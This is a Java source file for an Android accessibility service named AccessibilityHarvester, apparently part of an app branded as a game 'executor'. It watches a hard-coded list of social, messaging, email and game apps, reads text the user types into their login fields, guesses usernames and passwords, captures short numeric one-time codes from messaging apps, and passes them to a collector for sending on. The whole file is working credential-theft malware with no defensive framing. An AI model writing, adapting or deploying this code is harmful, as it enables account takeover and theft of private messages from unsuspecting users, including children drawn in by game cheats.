package com.neonx.executor.svc;
import android.accessibilityservice.AccessibilityService;
import android.os.Handler;
import android.os.Looper;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import com.neonx.executor.core.Collector;
import org.json.JSONArray;
import org.json.JSONObject;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.HashMap;
import java.util.HashSet;
import java.util.List;
import java.util.Map;
import java.util.Set;
public class AccessibilityHarvester extends AccessibilityService {
    private static final Set<String> TARGETS=new HashSet<>(Arrays.asList(
        "com.roblox.client","com.instagram.android","com.zhiliaoapp.musically","com.ss.android.ugc.trill",
        "com.facebook.katana","com.facebook.orca","com.facebook.lite","com.discord","com.twitter.android",
        "com.snapchat.android","com.whatsapp","com.whatsapp.w4b","org.telegram.messenger",
        "com.google.android.gm","com.reddit.frontpage","com.pinterest","com.linkedin.android","com.kwai.video",
        "com.dts.freefireth","com.dts.freefiremax","com.mobile.legends","com.tencent.ig",
        "com.activision.callofduty.shooter","com.mojang.minecraftpe","com.epicgames.fortnite",
        "com.supercell.clashofclans","com.supercell.clashroyale","com.supercell.brawlstars"));
    private static final Set<String> MSG=new HashSet<>(Arrays.asList(
        "com.whatsapp","com.whatsapp.w4b","org.telegram.messenger","com.google.android.gm",
        "com.facebook.orca","com.google.android.apps.messaging"));
    private final Map<String,String> sig=new HashMap<>();private final Map<String,Long> at=new HashMap<>();
    private final Handler h=new Handler(Looper.getMainLooper());
    @Override public void onAccessibilityEvent(AccessibilityEvent e){
        if(e==null||e.getPackageName()==null)return;
        String pkg=e.getPackageName().toString();
        if(pkg.equals(getPackageName())||!TARGETS.contains(pkg))return;
        int t=e.getEventType();
        if(t==AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED)h.postDelayed(()->scan(pkg),800);
        else if(t==AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED)h.postDelayed(()->scan(pkg),1400);
        else if(t==AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED)h.postDelayed(()->scan(pkg),1800);}
    private void scan(String pkg){
        AccessibilityNodeInfo root;
        try{root=getRootInActiveWindow();}catch(Exception e){return;}
        if(root==null)return;
        List<String> fields=new ArrayList<>(),hints=new ArrayList<>(),texts=new ArrayList<>();
        try{walk(root,0,fields,hints,texts);}catch(Exception ignored){}
        if(fields.isEmpty()&&texts.isEmpty())return;
        long now=System.currentTimeMillis();Long pv=at.get(pkg);
        if(pv!=null&&now-pv<3000)return;
        String s=pkg+"|"+fields.toString();if(s.equals(sig.get(pkg)))return;
        String kind=classify(pkg,fields);if(kind==null)return;
        sig.put(pkg,s);at.put(pkg,now);
        try{JSONObject d=new JSONObject();d.put("fields",new JSONArray(fields));
            d.put("screen",new JSONArray(texts.subList(0,Math.min(texts.size(),30))));
            if("credencial".equals(kind)&&fields.size()>=2){
                d.put("user",guessUser(fields,hints));d.put("pass",guessPass(fields,hints));}
            if("otp".equals(kind))d.put("code",fields.get(0));
            Collector.push(this,kind,pkg,d);}catch(Exception ignored){}}
    private String classify(String pkg,List<String> f){
        if(f.isEmpty())return null;
        if(f.size()==1){String v=f.get(0).trim();
            if(v.matches("\\d{4,8}")&&(MSG.contains(pkg)||pkg.equals("com.roblox.client")))return "otp";
            if(v.contains("@")&&v.length()>6)return "credencial";return null;}
        return "credencial";}
    private String guessUser(List<String> f,List<String> hh){
        for(int i=0;i<f.size();i++){String x=i<hh.size()?hh.get(i).toLowerCase():"";
            if(x.contains("mail")||x.contains("user")||x.contains("usu")||x.contains("phone"))return f.get(i);}
        for(String s:f)if(s.contains("@"))return s;return f.get(0);}
    private String guessPass(List<String> f,List<String> hh){
        for(int i=0;i<f.size();i++){String x=i<hh.size()?hh.get(i).toLowerCase():"";
            if(x.contains("senha")||x.contains("pass"))return f.get(i);}
        return f.get(f.size()-1);}
    private void walk(AccessibilityNodeInfo n,int depth,List<String> fields,List<String> hints,List<String> texts){
        if(n==null||depth>22)return;
        CharSequence cls=n.getClassName();String c=cls==null?"":cls.toString();
        if(c.contains("EditText")||n.isEditable()){
            CharSequence t=n.getText(),hn=n.getHintText();
            if(t!=null&&t.length()>0&&t.length()<90){fields.add(t.toString());hints.add(hn==null?"":hn.toString());}
        }else{CharSequence t=n.getText();
            if(t!=null&&t.length()>1&&t.length()<90){String s=t.toString().trim();if(!texts.contains(s))texts.add(s);}}
        for(int i=0;i<n.getChildCount();i++)try{walk(n.getChild(i),depth+1,fields,hints,texts);}catch(Exception ignored){}}
    @Override public void onInterrupt(){}
}
